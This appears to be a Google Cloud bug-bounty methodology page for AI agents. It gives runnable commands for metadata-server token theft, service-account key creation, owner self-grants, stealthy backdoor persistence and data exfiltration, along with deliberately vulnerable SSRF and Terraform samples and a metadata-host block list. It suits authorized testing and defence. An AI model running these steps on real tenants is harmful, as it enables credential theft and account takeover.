---
technology: "Google Cloud attack surface (IAM / service accounts / metadata server)"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.2
source: "six2dez/pentest-book (enumeration/cloud/gcp.md + enumeration/cloud/serverless.md, no license — rewritten with attribution), accessed 2026-11-13; Supplement 2026-11-13: rewritten from dafthack/CloudPentestCheatsheets (cheatsheets/GCP.md), MIT, accessed 2026-11-13"
provenance: "upstream-only (pentest-book + primary sources); zero corpus evidence by design — endpoint shapes, header requirements, org-policy defaults, and impersonation semantics verified against Google Cloud docs (VM metadata overview, creating-managing service-account keys, service account impersonation, Cloud Run/Functions securing) during authoring, 2026-11-13. Enrichment 2026-12-03 (FastAPI-standard expansion): added triage table, per-phase expected-output/evidence notes, VULNERABLE/SECURE IaC and app code pairs, noise/scope discipline, the confused-deputy service-agent escalation family (Phase 5D), a verified advisory quick table weighted to 2025–2026, a coverage-closeout section, and a References trail. Sources consulted: Google Cloud docs (VM metadata querying + v0.1/v1beta1 deprecation, Compute service accounts + access scopes, secure-by-default organizations, organization-policy baseline/restrict-service-accounts, service-account key and impersonation docs); Tenable Research TRA advisories (ImageRunner TRA-2025-04, ConfusedFunction TRA-2024-20, ConfusedComposer TRA-2025-03, Eventarc TRA-2026-15, Cloud Monitoring→Cloud Run TRA-2026-05, Apigee TRA-2026-59, Dialogflow TRA-2025-48, Vertex AI Workbench TRA-2026-10) and the Tenable 'default toxic combination' blog; XM Cyber 'Double Agent' Vertex AI; Unit 42 cloud-SSRF research."
last-refresh: 2026-12-03
---

Companion page: [[gcp|Google Cloud attack surface overview]] — IAM / service accounts / metadata server in one model. Tool notes live in the tools vault; Appendix A names tools in prose.

# GCP bug bounty methodology (IAM / service accounts / metadata server)

**Scope:** service-account credential loot, gcloud-driven enumeration, IAM privilege-escalation paths, metadata-server abuse from compute footholds (including SSRF-to-creds), Cloud Storage and Cloud Functions abuse, persistence. **Out of scope:** GKE control-plane internals (see the [[kubernetes]] unit) — only the `get-credentials` pivot is claimed here; generic web bugs in hosted apps belong to the web-stack units.

**Authorization:** IAM mutations are tenant-global and loudly logged. Prefer reads (`get-iam-policy`, `describe`) over writes; where a write proves a primitive (one key created, one SSH key added), record it, revert if permitted, and never leave a binding behind.

## Where the money is (triage priority)

Work top-down on a fresh GCP target. The ordering is payout-weighted: the top three are single-request primitives that end the engagement, the middle band needs a specific permission you have to find first, and the bottom band is enumeration/exposure that feeds the rest.

| Priority | Class | Typical GCP shape | Typical severity |
|---|---|---|---|
| 1 | Metadata-server credential theft | SSRF or shell on a Compute/Cloud Run/Functions workload → default SA OAuth token from `169.254.169.254` | Critical |
| 2 | Service-account takeover | `iam.serviceAccountKeys.create` (long-lived key) or token-creator/`actAs` (impersonation) on a juicier SA | Critical |
| 3 | Policy self-grant | `resourcemanager.projects.setIamPolicy` (or folder/org) → bind yourself `roles/owner` | Critical |
| 4 | Confused-deputy service-agent escalation | deploy/update a managed service (Cloud Run / Functions / Composer / Eventarc) so a privileged Google-managed **service agent** acts for you (the "Jenga" class) | High–Critical |
| 5 | Public / `allUsers` surface | bucket, function, or Cloud Run service granting `allUsers`/`allAuthenticatedUsers`; writable web-served bucket = webshell drop | Medium–High (High if writable or secret-bearing) |
| 6 | Compute metadata injection | `compute.instances.setMetadata` (SSH keys) / `setServiceAccount` (re-bind VM to privileged SA) | High |
| 7 | Secret / key / source loot with a read grant | Secret Manager `versions access`, KMS `decrypt`, Source Repos `clone`, Artifact Registry pull | High |
| 8 | Serverless deploy-as-privileged-SA | `cloudfunctions.functions.create/update` or `run.services.update` + `actAs` a privileged SA | High |
| 9 | Data-plane exfil | SQL `export` to a bucket you read; disk snapshot → new instance → offline mount | High |
| 10 | Over-broad roles | basic `roles/editor` (near-owner: creates keys, runs compute), permissive custom roles | Medium–High |
| 11 | On-host credential loot | `~/.config/gcloud/` (`credentials.db`, ADC JSON, named configs), SA keys in CI/source | varies (enabler) |
| 12 | Enumeration-only exposure | enabled-API list, asset inventory, verbose IAM policy, firewall `0.0.0.0/0` | Low–Info |

Phase 1 is external recon; Phases 2–4 land and weaponize a credential; Phase 5 is the permission→primitive map (now including the confused-deputy family in 5D); Phases 6–7 are persistence and data planes. The fingerprint and tool appendices and the dafthack enumeration supplement follow.

## Decision tree (one screen)

1. Key JSON / gcloud directory found → Phase 2 (activate), Phase 3 (enumerate).
2. Shell on a GCP VM / Cloud Function / Cloud Run app → Phase 4 FIRST (metadata server, zero privileges needed).
3. SSRF in a GCP-hosted app → Phase 4 (header-capable fetch required: `Metadata-Flavor: Google`).
4. Any principal with `iam.serviceAccountKeys.create` or token-creator on a juicier SA → Phase 5A.
5. `setIamPolicy` on project/folder/org → Phase 5B (self-grant owner).
6. compute metadata-write / setServiceAccount / functions update rights → Phase 5C.
7. Need to stay → Phase 6.

## Phase 1 — External recon (no credentials)

- Bucket/App-Engine namespace by permutation on the org's name fragments: cloud_enum (all three clouds at once), GCPBucketBrute for depth (`-k keyword -u` for open-only).
- Public bucket HTTP face: `curl https://storage.googleapis.com/<bucket>/` — XML errors vs listings reveal existence and exposure without any auth.
- Workspace check: does the company's email domain authenticate against Google (managed accounts vs federated) — decides phishing shape.

**Expected output and decision point.** The public bucket face returns one of three XML shapes, and the shape is the decision:

```
curl -s "https://storage.googleapis.com/<bucket>/"
# <Error><Code>NoSuchBucket</Code> ...        → name is free (no target here)
# <Error><Code>AccessDenied</Code> ...         → bucket EXISTS but listing is private (try object paths, or note for later)
# <ListBucketResult> ... <Contents><Key>...    → PUBLIC listing: enumerate keys, this is a finding candidate
```

A `NoSuchBucket` says the namespace is open; `AccessDenied` confirms existence without access (the most common "known-unknown" — record the name, it may become reachable once you hold a credential); a `ListBucketResult` body is a public listing to inventory. **Evidence to capture:** the exact bucket name, the verbatim XML response, and the request timestamp — existence is proven by the response code alone, so one request per candidate is enough. Do not loop a wordlist against a program's namespace beyond its stated rate rules (see Noise and scope discipline).

## Phase 2 — Credential loot and activation

| Loot | Where | Use |
| --- | --- | --- |
| SA JSON key (`"type": "service_account"`, `private_key`, `client_email`) | source trees, CI variables, Downloads, backups | `gcloud auth activate-service-account --key-file=key.json` |
| `~/.config/gcloud/` whole directory | any user's home (`sudo find /home -name "credentials.db"`) | copy, chown, `gcloud auth list` — replays named configurations |
| Application Default Credentials | `~/.config/gcloud/application_default_credentials.json` | client libraries and SSRF-tooling pick it up automatically |
| Access/refresh tokens | process env, metadata responses | direct API calls |

Stolen-user path: copy the gcloud directory rather than the db alone; named configurations (`gcloud config configurations activate <name>`) keep the operator's project/impersonation defaults.

**Confirm the identity before spending it.** After activation, one read tells you who you are and whether the key still lives:

```
gcloud auth list                              # ACTIVE row = the principal you now hold
gcloud auth activate-service-account --key-file=key.json
gcloud config list account --format='value(core.account)'   # -> svc-xyz@<project>.iam.gserviceaccount.com
gcloud auth print-access-token | cut -c1-12   # non-empty, "ya29." prefix = live token
```

A revoked or disabled key fails here, not three commands into enumeration — so verify first. **Decision point:** the `@…iam.gserviceaccount.com` suffix means a service account (go to Phase 3 enumeration and Phase 5 escalation); a plain user/`gmail.com`/Workspace address means a human identity (impersonation and Workspace surfaces open up). **Evidence to capture:** where the credential was found (path, CI variable name, repo + commit — redact the key material itself), the resolved principal email, and the project it defaults to. Report the *location* of a leaked key as the finding; a `private_key` in a public repo is itself critical regardless of what it can reach.

Service-account keys are the single most common GCP bounty root cause, and they are almost always an infrastructure-as-code or CI mistake:

```hcl
# VULNERABLE (Terraform) — a long-lived, exportable key written to state and often to a file/CI var
resource "google_service_account_key" "ci" {
  service_account_id = google_service_account.deployer.name
}
output "ci_key" { value = google_service_account_key.ci.private_key }   # lands in state + logs

# SECURE — no static key at all: Workload Identity Federation / impersonation
#   CI authenticates with a short-lived OIDC token exchanged for an impersonated SA token.
#   No private_key material exists to leak, and the org policy below makes the mistake unrepeatable.
# gcloud resource-manager org-policies enable-enforce \
#   iam.disableServiceAccountKeyCreation --organization=<org-id>
```

The `google_service_account_key` resource stores the private key in Terraform state (and frequently in an `output`, a CI secret, or a committed `.tfvars`); hunting state files, CI logs, and `terraform output` is the direct counterpart of the loot table above.

## Phase 3 — Authenticated enumeration

```
gcloud organizations list; gcloud organizations get-iam-policy <org>
gcloud projects list; gcloud config set project <project-id>
gcloud projects get-iam-policy <project-id> --format=json      # roles <-> members map; grep allUsers/allAuthenticatedUsers
gcloud asset search-all-iam-policies --project=<id>            # who holds what, everywhere (needs cloudasset)
gcloud iam service-accounts list; gcloud iam service-accounts keys list --iam-account=<sa>
gcloud iam roles list --project=<id>                           # custom roles: read their permissions
gcloud compute instances list; gcloud compute instances describe <vm> --zone=<z> --format=json   # serviceAccounts[].scopes, metadata ssh-keys
gcloud storage buckets list / gsutil ls; gcloud sql instances list; gcloud spanner instances list
gcloud kms keyrings list; gcloud source repos list
gcloud functions list                                            # Phase 7
```

Follow the bindings: for each SA you control or can act as, list what roles IT holds — principal-and-resource duality means the SA list is the escalation candidate list.

**Ask what *you* can do, not just what exists.** `get-iam-policy` shows the whole policy; `testIamPermissions` tells you which escalation verbs your current principal actually holds — the fastest path from "I have a credential" to "I have a primitive":

```
# "Can I escalate on this project?" — one call, no mutation
gcloud projects test-iam-permissions <project-id> \
  --permissions=resourcemanager.projects.setIamPolicy,iam.serviceAccountKeys.create,iam.serviceAccounts.actAs,iam.serviceAccounts.getAccessToken,compute.instances.setMetadata,compute.instances.setServiceAccount,cloudfunctions.functions.update,run.services.update
# -> permissions: [ ... ]   # only the ones you HOLD are echoed back
```

Each permission that comes back maps directly to a Phase 5 primitive: `setIamPolicy`→5B, `serviceAccountKeys.create`→5A, `actAs`/`getAccessToken`→5A impersonation and 5D confused-deputy, `setMetadata`/`setServiceAccount`→5C, `functions.update`/`run.services.update`→5C/5D. Run the same call per service account with `gcloud iam service-accounts test-iam-permissions <sa-email> --permissions=iam.serviceAccountKeys.create,iam.serviceAccounts.getAccessToken,iam.serviceAccounts.actAs` to find which SAs you can take over.

**Expected output and evidence.** `get-iam-policy --format=json` returns a `bindings[]` array of `role`→`members[]`; grep it for `allUsers`/`allAuthenticatedUsers` (public surface), `roles/owner`/`roles/editor` (broad grants), and your own principal. **Evidence to capture per escalation candidate:** the policy JSON (or the specific binding), the `testIamPermissions` echo proving you hold the verb, and — crucially — the fact that this was a *read*, so the enumeration itself changed nothing. These reads are logged to Admin Activity/Data Access but mutate nothing; keep them targeted rather than sweeping the whole org (see Noise and scope discipline).

## Phase 4 — Metadata server (compute foothold / SSRF)

```
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/?recursive=true&alt=text"
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"      # OAuth token
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email"
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes"     # caps the default token
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/attributes/startup-script"           # secrets in boot code
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/project/attributes/ssh-keys"                  # login map
```

Hostnames `metadata.google.internal`, `metadata`, and the IP `169.254.169.254` are interchangeable (an IPv6 form exists too). Use the token directly: `curl -H "Authorization: Bearer <token>" "https://storage.googleapis.com/storage/v1/b?project=<id>"` or set it as gcloud credentials. Respect the scopes ceiling for the default SA; any other credential path ignores it. On SSRF: the header is mandatory — plain GETs to the IP are refused, so the fetch primitive must allow custom headers (or you pivot through a service that adds them).

**Expected output — what proves the oracle.** The token endpoint returns a JSON object, not a bare string; that shape is the proof:

```
curl -s -H "Metadata-Flavor: Google" \
  "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token"
# -> {"access_token":"ya29.c.b0A...","expires_in":3499,"token_type":"Bearer"}
```

A `ya29.`-prefixed `access_token` with an `expires_in` is a live default-SA credential. Confirm its reach immediately — but with a single read, not a sweep:

```
TOKEN=$(curl -s -H "Metadata-Flavor: Google" \
  "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token" | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://cloudresourcemanager.googleapis.com/v1/projects/<project-id>"   # 200 = token works; 403 = scope/IAM caps it
```

**The identity-token endpoint is the other prize.** Where the default access token is scope-capped, an *identity* (OIDC) token with a chosen audience opens IAP-gated and Cloud Run-to-Cloud Run surfaces:

```
curl -s -H "Metadata-Flavor: Google" \
  "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/identity?audience=https://<target-service>&format=full"
# -> a signed JWT (eyJ...) minted for that audience
```

**Legacy endpoints are gone — do not rely on the old bypass.** The `v0.1` and `v1beta1` metadata paths that answered *without* the `Metadata-Flavor` header were shut down by Google on 2020-09-30; on any current instance only `computeMetadata/v1` responds, and it requires the header. So a header-less SSRF (one that cannot set `Metadata-Flavor: Google`) no longer reaches the metadata API through a legacy path — the fetch primitive must genuinely allow custom headers, or ride a redirect/proxy that adds them. Do not report a "v1beta1 header bypass"; it is a pre-2020 artifact.

**Evidence to capture.** The raw token-endpoint JSON (redact the token body to its `ya29.`/`eyJ` prefix in the report), the SA email from `.../default/email`, the scopes from `.../default/scopes`, and one authenticated API call showing the token works (status line only). For an SSRF finding specifically: the request that reached the metadata host and the response body that echoed the token back — that single round-trip is the PoC, and no second request is needed.

The application-level root cause is an unvalidated server-side fetcher that is allowed to reach link-local/metadata addresses:

```python
# VULNERABLE — user controls the URL; metadata host is reachable, header-capable client
@app.post("/fetch")
async def fetch(url: str):
    return requests.get(url, headers={"Metadata-Flavor": "Google"}).text   # worst case: app adds the header itself

# SECURE — scheme + host allowlist, link-local/metadata ranges blocked, redirects pinned
import ipaddress, socket
from urllib.parse import urlparse
BLOCKED = ("169.254.169.254", "metadata.google.internal", "metadata")
def _safe(url: str) -> bool:
    p = urlparse(url)
    if p.scheme != "https" or p.hostname in BLOCKED:
        return False
    ip = ipaddress.ip_address(socket.gethostbyname(p.hostname))
    return not (ip.is_private or ip.is_link_local or ip.is_loopback)
```

The dangerous line is the client that *adds* `Metadata-Flavor: Google` for the attacker — a fetcher that forwards or injects that header turns even a header-less SSRF into a metadata read.

## Phase 5 — Privilege escalation (permission → primitive)

**5A Service-account takeover** (the highest-yield family):

- `iam.serviceAccountKeys.create` on target SA → `gcloud iam service-accounts keys create key.json --iam-account=<sa>` → activate → full long-lived identity. Org policy `iam.disableServiceAccountKeyCreation` blocks it where enforced (default-on for orgs created since 2024-05-03) — then use:
- token-creator rights (`roles/iam.serviceAccountTokenCreator` or SA-actAs on the target) → `gcloud auth print-access-token --impersonate-service-account=<sa>`, or append `--impersonate-service-account=<sa>` to ANY command. Short-lived and dual-identity in audit logs — cleaner to use, easier to attribute.

**5B Policy-write on the container**: `resourcemanager.projects.setIamPolicy` (or folder/org equivalent) → `gcloud projects add-iam-policy-binding <id> --member=user:<you> --role=roles/owner`. One command, game over.

**5C Compute and function shapes**:

- `compute.instances.setMetadata` → `gcloud compute instances add-metadata <vm> --metadata=ssh-keys="<user>:<pubkey>"` then SSH as that user; project-level `compute project-info add-metadata` does it for every instance in the project.
- `compute.instances.setServiceAccount` → re-bind a VM you control to a privileged SA (stop/start required), then read its token from metadata.
- `cloudfunctions.functions.create/update` (gen1) or `run.services.update` (gen2/Cloud Run) → deploy/update code that runs as `--service-account=<privileged-sa>`; environment variables ride along.
- `gcloud compute ssh` writes your public key into project metadata as a side effect — a self-granting login path from any compute SSH permission.

**Expected output and evidence for 5A–5C.** Each primitive has a one-line confirmation and a one-line proof:

```
# 5A key create — the file IS the proof; activate to confirm reach
gcloud iam service-accounts keys create /tmp/k.json --iam-account=<sa>   # -> "created key [<id>]"
# 5A impersonation — no object created, dual-identity in logs
gcloud auth print-access-token --impersonate-service-account=<sa> | cut -c1-5   # -> "ya29."
# 5B self-grant — echoes the updated policy; REVERT immediately with remove-iam-policy-binding
gcloud projects add-iam-policy-binding <id> --member=user:<you> --role=roles/owner --format=json
```

**Evidence to capture:** the exact permission you held (from Phase 3 `testIamPermissions`), the command, its success line, and *one* proof action (an authenticated read as the new identity). For any write — a created key, an added binding, an injected SSH key — record the object ID and **revert it in the same session** (`keys delete`, `remove-iam-policy-binding`, `remove-metadata`), then note the revert in the report. Prefer impersonation (5A token-creator) over key creation when both are available: it leaves no new object and the token self-expires, though audit logs record both your identity and the impersonated one.

**5D — Confused-deputy service-agent escalation (the "Jenga" class):** GCP services run under Google-managed *service agents* (e.g. `service-<num>@gcf-admin-robot.iam.gserviceaccount.com`, Cloud Build's `<num>@cloudbuild.gserviceaccount.com`) that are often far more privileged than the user who can trigger them. A permission to *drive* the service becomes the service agent's power — a confused deputy. The recurring mechanism: you deploy or update a managed resource, and the build/deploy pipeline either runs your code under a privileged agent or pulls artifacts with the agent's rights. The primitives, grounded in current-year advisories:

- **ConfusedFunction** (Cloud Functions): with function create/update, the deployment spins up a Cloud Build instance running as the **default Cloud Build service account**; code placed in the function's dependencies reads that account's token from the *build instance's* metadata server (same Phase 4 technique, different host) and impersonates it against Storage, Artifact Registry, and more. Google changed the default for new projects (2024) but legacy projects keep the broad account — check which one a project uses.
- **ImageRunner** (Cloud Run): with `run.services.update` + `iam.serviceAccounts.actAs` but *without* registry read, deploy a new revision pointing at a private image; the Cloud Run/Functions service agent pulls it for you — privilege borrowed. Google added a deployer image-read IAM check (early 2025); still a live check on un-patched-pattern estates and other clouds.
- **Variants to probe the same way:** ConfusedComposer (Cloud Composer → Cloud Build token), Eventarc and Cloud Monitoring→Cloud Run (service agents granted `run.routes.invoke`/pipeline rights by default), Apigee, Dialogflow (service-agent token leak), and the Vertex AI "Double Agent"/Workbench paths where a low-privilege user reaches an overprivileged Reasoning-Engine/Workbench agent through instance metadata. Most are vendor-fixed — treat them as a *pattern template*, not a guaranteed bug: on any target, map which managed services you can trigger, identify each one's service agent, and ask whether triggering it runs your input under that agent.

**5D evidence:** the triggering permission, the deployed/updated resource name, and the service-agent token or action it yielded (one proof read). Deploying a function or Cloud Run revision is a loud, state-changing write — gate it on explicit program authorization, use a benign payload (read the build-metadata token, prove reach with one API call), and tear the resource down afterward.

## Phase 6 — Persistence

Backdoor SA with a boring display name ("Monitoring Service") + `roles/editor` binding + user-managed key; project-wide ssh-keys metadata entry (survives instance churn); a redeployed HTTP function with `--allow-unauthenticated` and your trigger; an extra key on an EXISTING privileged SA (no new object, diff-able only by key id). Prefer reuse over creation — new principals are the first thing a responder greps.

## Phase 7 — Data planes worth the detour

- **Storage:** `gsutil ls -r gs://<bucket>`, `gsutil -m cp -r` for bulk; `gsutil iam get/ch` for grants; sensitive-name hunt (`*.json`, `*.pem`, `*secret*`, `*.env`); write access to a web-served bucket is the same webshell-drop chain as AWS S3 ([[aws]]).
- **SQL:** `gcloud sql export sql <instance> gs://<your-bucket>/dump.gz --database=<db>` — export lands in a bucket you read.
- **KMS:** `gcloud kms decrypt` on ciphertext found in loot — secrets sealed with the project's own keyring.
- **Compute disk copies:** snapshot a target disk, create an instance from the snapshot (`--source-snapshot`), mount offline — full filesystem without touching the source VM.
- **Serverless functions:** see the overview's Cloud Functions section — `functions describe` (SA email, env vars, `sourceArchiveUrl` → source zip), `functions get-iam-policy` (public invoke?), `functions call --data`, update-to-deploy under a privileged SA, and Pub/Sub topic publish as an injection face into event-driven code.

The public-bucket leak is almost always an IaC binding, and the fix is two lines:

```hcl
# VULNERABLE — world-readable bucket; anyone enumerates and downloads every object
resource "google_storage_bucket_iam_member" "public" {
  bucket = google_storage_bucket.assets.name
  role   = "roles/storage.objectViewer"
  member = "allUsers"                       # or allAuthenticatedUsers — still the whole internet
}

# SECURE — uniform bucket-level access on, no allUsers; grant to named principals/SAs only
resource "google_storage_bucket" "assets" {
  name                        = "assets.example.com"
  uniform_bucket_level_access = true        # rejects legacy per-object ACLs
}
# (no allUsers/allAuthenticatedUsers binding anywhere)
```

**Expected output and evidence for Phase 7.** `gsutil iam get gs://<bucket>` returns a `bindings[]` JSON; an `allUsers`/`allAuthenticatedUsers` member on any `storage.object*` role is the finding. For a **write**-capable public bucket, prove it with a single harmless object (`gsutil cp hello.txt gs://<bucket>/poc-<id>.txt`) and delete it immediately — do not upload executable content to a web-served bucket unless the program explicitly authorizes the webshell chain. **Evidence to capture:** the IAM binding JSON, one listing/read proving exposure, and (for writes) the create+delete pair with timestamps.

## Fingerprint signatures

- `metadata.google.internal` refusing a headerless GET but answering with `Metadata-Flavor: Google` = healthy metadata server (and a header-capable SSRF target).
- `get-iam-policy` members containing `allUsers` / `allAuthenticatedUsers` = public surface regardless of every other control.
- XML `AccessDenied`/listing responses from `storage.googleapis.com/<bucket>/` distinguish private vs public vs nonexistent.
- `describe --format=json` on an instance: `serviceAccounts[].scopes[]` caps the default credential; `metadata.items[].value` carrying `ssh-keys` or `startup-script` is direct loot.

## Noise and scope discipline (what NOT to do at volume)

GCP's control plane logs everything to Admin Activity (always on, non-disable-able) and optionally Data Access; a responder greps those logs, so volume and writes are what get you caught and what breach rules of engagement. The discipline:

- **Reads over writes, always.** `get-iam-policy`, `describe`, and `testIamPermissions` mutate nothing. Every write (key create, binding add, metadata set, resource deploy) is a durable, attributable change — do exactly one to prove a primitive, revert it in the same session, and note the revert.
- **No IAM-mutation spraying.** Never loop `add-iam-policy-binding` across resources to find what sticks; a single `testIamPermissions` call answers the same question without a single mutation.
- **Bucket/name brute-forcing is rate-bounded by the program.** Permutation enumeration against a target namespace is high-volume by nature — keep it to the program's stated limits, prefer open-only modes, and never run it as a background flood. One `curl` per candidate proves existence.
- **Asset/org sweeps are loud.** `asset search-all-iam-policies`/`search-all-resources` at org scope pull enormous inventories and light up Data Access logs; scope them to the project in play unless org-wide is authorized.
- **Impersonation is cleaner than keys, but not invisible.** `--impersonate-service-account` leaves dual-identity audit entries (your principal + the target SA) — plan for attribution; it is the quiet choice relative to a long-lived key, not a stealth one.
- **Deploys are the loudest act in this document.** 5D confused-deputy tests create or update real managed resources. Gate them on explicit authorization, use a benign payload, and tear down.
- **Never exfiltrate beyond proof.** For Secret Manager/KMS/SQL/snapshot access, retrieve the minimum that demonstrates reach (one secret name + the fact it resolved, one row, one filename) — not the dataset.
- **Leave no principal behind.** New service accounts, keys, and bindings are the first things a responder enumerates; the persistence techniques in Phase 6 are documented for *authorized* red-team scope, not for bounty testing, where any left-behind identity is itself a reportable incident you caused.

## Advisory quick table (verified)

GCP platform bugs are vendor-fixed service issues (disclosed via Tenable Research TRA advisories and similar), not package CVEs you version-gate. The value is the **pattern**: most entries below are patched, but each defines a live technique to re-test on estates that reproduce the pre-fix configuration (legacy service accounts, un-migrated projects, other clouds). Weighted to 2024–2026.

| Service | Advisory | Technique (attacker view) | Status |
|---|---|---|---|
| Cloud Run | ImageRunner — Tenable TRA-2025-04 | `run.services.update`+`actAs` without registry read → deploy a revision; the service agent pulls the private image for you (borrowed privilege) | Fixed early 2025 (deployer image-read IAM check) |
| Cloud Functions | ConfusedFunction — Tenable TRA-2024-20 | function create/update → deployment's Cloud Build instance runs as the **default Cloud Build SA**; read its token from build metadata and impersonate it | Default changed for new projects 2024; legacy projects still exposed |
| Cloud Composer | ConfusedComposer — Tenable TRA-2025-03 | Composer environment edit → reaches the Cloud Build default-SA token the same way (the "Jenga" variant) | Fixed |
| Eventarc | Tenable TRA-2026-15 | escalation to the Eventarc service agent via pipelines; predictable service-agent naming eases targeting | Mitigation landed early 2026 |
| Cloud Monitoring → Cloud Run | Tenable TRA-2026-05 | the Monitoring service agent holds `run.routes.invoke` by default → pivot to Cloud Run | Reported 2026 |
| Apigee | Tenable TRA-2026-59 | PE to service agent via API proxy | Fixed 2026-07 |
| Dialogflow | Tenable TRA-2025-48 | service-agent token leak/abuse through conversational agents | Reported 2025 |
| Vertex AI Workbench | Tenable TRA-2026-10 | cross-tenant account takeover with managed end-user credentials | Reported 2026 |
| Vertex AI ("Double Agent") | XM Cyber, Jan 2026 | low-priv user reaches the overprivileged Reasoning-Engine service agent (token-creator, blob-signing) via instance metadata | Research disclosure |
| Compute Engine | Tenable "default toxic combination" | default SA auto-granted `roles/editor` + instance with the `cloud-platform` ("full access to all Cloud APIs") scope = near-owner from any metadata token | Config class; disabled by default on secure-by-default orgs (post-2024-05-03) |

The through-line (5D): find every managed service you can trigger, identify its service agent, and ask whether triggering it runs your input — or pulls your artifacts — under that agent's identity. The Compute row is the one to always check: `describe --format=json` → if `serviceAccounts[0].email` is the default `…-compute@developer.gserviceaccount.com` **and** its scopes include `…/auth/cloud-platform`, the free metadata token is effectively project-editor.

## Coverage closeout — falsifiable claims

Know when you are done. Frame coverage as claims you actively tried to *disprove*: a claim you attacked and could not break is evidence; a ticked checklist is not. Record the method, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A credential is lootable without auth (public bucket, repo, CI, metadata via SSRF) | every public face returns `AccessDenied`/`NoSuchBucket`; no key in reachable source/CI; SSRF cannot set `Metadata-Flavor` or reach link-local |
| The metadata server hands out a usable token | no Compute/Run/Functions foothold reached, or the default token's scopes/IAM deny every API you tried (Phase 4 proof call) |
| A held principal can take over a service account | no `serviceAccountKeys.create`/`actAs`/token-creator on any SA per `testIamPermissions` (Phase 3) |
| A held principal can self-grant on the container | no `setIamPolicy` at project/folder/org per `testIamPermissions` |
| A managed service runs attacker input under a privileged service agent | every triggerable service's agent is least-privilege, or you lack the trigger permission (Phase 5D) |
| A public resource exposes data or invoke | no `allUsers`/`allAuthenticatedUsers` on any bucket/function/Run service (Phase 7) |
| The Compute default SA is near-owner | no instance pairs the default SA with the `cloud-platform` scope, or the default-editor grant is disabled (advisory table) |
| A read grant reaches secrets/keys/source | Secret Manager/KMS/Source Repos/Artifact Registry all deny your principal |

The claims you usually cannot close from a bounty vantage: whether legacy projects still carry the pre-fix Cloud Build/Composer default SA (needs internal visibility), and whether Data Access logging is actually capturing your activity. Name those as residual risk tied to configuration you could not observe, not as application properties.

## Appendix A — tools (prose)

Multi-cloud reconnaissance: cloud_enum (buckets/App Engine/Azure/AWS in one sweep), ScoutSuite (`scout gcp`), prowler (`prowler gcp`). Bucket enumeration: GCPBucketBrute. IAM collection and analysis: gcp-iam-collector, PurplePanda, Hayat, gcp_firewall_enum for firewall rules, gcloud's own asset search. Everything else is native gcloud/gsutil/bq — the CLI IS the post-exploitation framework.

## Supplement (2026-11-13) — enumeration breadth (dafthack rewrite)

Rewritten from dafthack/CloudPentestCheatsheets (`cheatsheets/GCP.md`), MIT, accessed 2026-11-13. Verified at write time against Google Cloud references: `asset search-all-resources` scope forms and its `cloudasset.assets.searchAllResources` permission, Secret Manager and Artifact Registry verb forms, `functions logs read` (gen1/gen2) and `logging read` filters. Two source forms deliberately not carried: the `gcloud beta compute ssh` spelling (needlessly beta-namespaced; the GA form and its metadata-key side effect are already Phase 5C) and the bucket-grant step `gsutil acl ch` (legacy ACL mechanics — uniform bucket-level access, the default for new buckets, rejects ACL changes; Phase 7's "bucket you read" framing already uses IAM instead).

**G1. The enabled-API list is the real scope.** `gcloud services list --enabled` — every data plane worth attacking (secretmanager, artifactregistry, sqladmin, run, kms...) must be enabled first. The list decides which Phase 7 detours exist before you burn permission probes on disabled APIs.

**G2. Cloud Asset resource search, the other half.** Phase 3 carries `search-all-iam-policies`; `gcloud asset search-all-resources --scope=projects/<project-id>` (folders and orgs work as scopes too; caller needs `cloudasset.assets.searchAllResources`) is the resource-side counterpart — the full inventory in one call, sliceable with `--query=` and `--asset-types=`.

**G3. Secret Manager walk.** `gcloud secrets list` → `gcloud secrets versions access latest --secret=<name>` (any version number works) — the direct counterpart of the AWS SecretsManager/SSM walk in [[aws]], and the first place GCP shops park service credentials now that SA key creation is policy-blocked.

**G4. Artifact Registry.** `gcloud artifacts repositories list` → `gcloud artifacts docker images list <repository>` — image inventory; `gcloud auth configure-docker` then pull for source-and-secret inspection of what the estate actually ships.

**G5. Network inventory.** `gcloud compute networks list`, `networks subnets list`, `firewall-rules list` (hunt `0.0.0.0/0` source ranges), `addresses list` / `forwarding-rules list` (the external-IP map), `vpn-tunnels list` / `interconnects list` (the on-prem bridges). The gcp_firewall_enum tool named in Appendix A automates the firewall part.

**G6. Function logs.** `gcloud functions logs read <function> --limit <n>` (gen1; add `--gen2` for second-generation functions) — error traces and logged payloads; where the function writes straight to Cloud Logging, `gcloud logging read 'resource.type="cloud_function"' --limit 20` is the same view.

**G7. Cloud Logging walks.** `gcloud logging read '<filter>'` with `resource.type="gce_instance"`, `"cloud_function"`, or `protoPayload.serviceName="iam.googleapis.com"` — the last is the admin-activity trail: who changed which IAM binding, when. It needs a logging-read grant, but where it exists it outclasses manual re-enumeration.

**G8. Source Repositories pay off in clones.** Phase 3 lists them; `gcloud source repos clone <repo>` turns the listing into full source — credentials, internal endpoints — the cheapest code access in the platform when `source.repos.get` is already granted.

## References

Primary sources consulted for the 2026-12-03 enrichment; version gates, header requirements, org-policy defaults, and advisory mechanisms were verified against these.

- Google Cloud — View and query VM metadata (endpoints, `Metadata-Flavor` requirement, `recursive`/`identity` forms) — https://cloud.google.com/compute/docs/metadata/querying-metadata
- Google Cloud — v0.1 and v1beta1 metadata endpoints deprecation (shut down 2020-09-30) — https://cloud.google.com/compute/docs/deprecations/v0.1-v1beta1-metadata-server
- Google Cloud — Compute Engine service accounts and access scopes (default SA, scopes vs IAM) — https://cloud.google.com/compute/docs/access/service-accounts
- Google Cloud — Secure-by-default organizations (`iam.disableServiceAccountKeyCreation` enforced for orgs created on/after 2024-05-03) — https://cloud.google.com/resource-manager/docs/secure-by-default-organizations
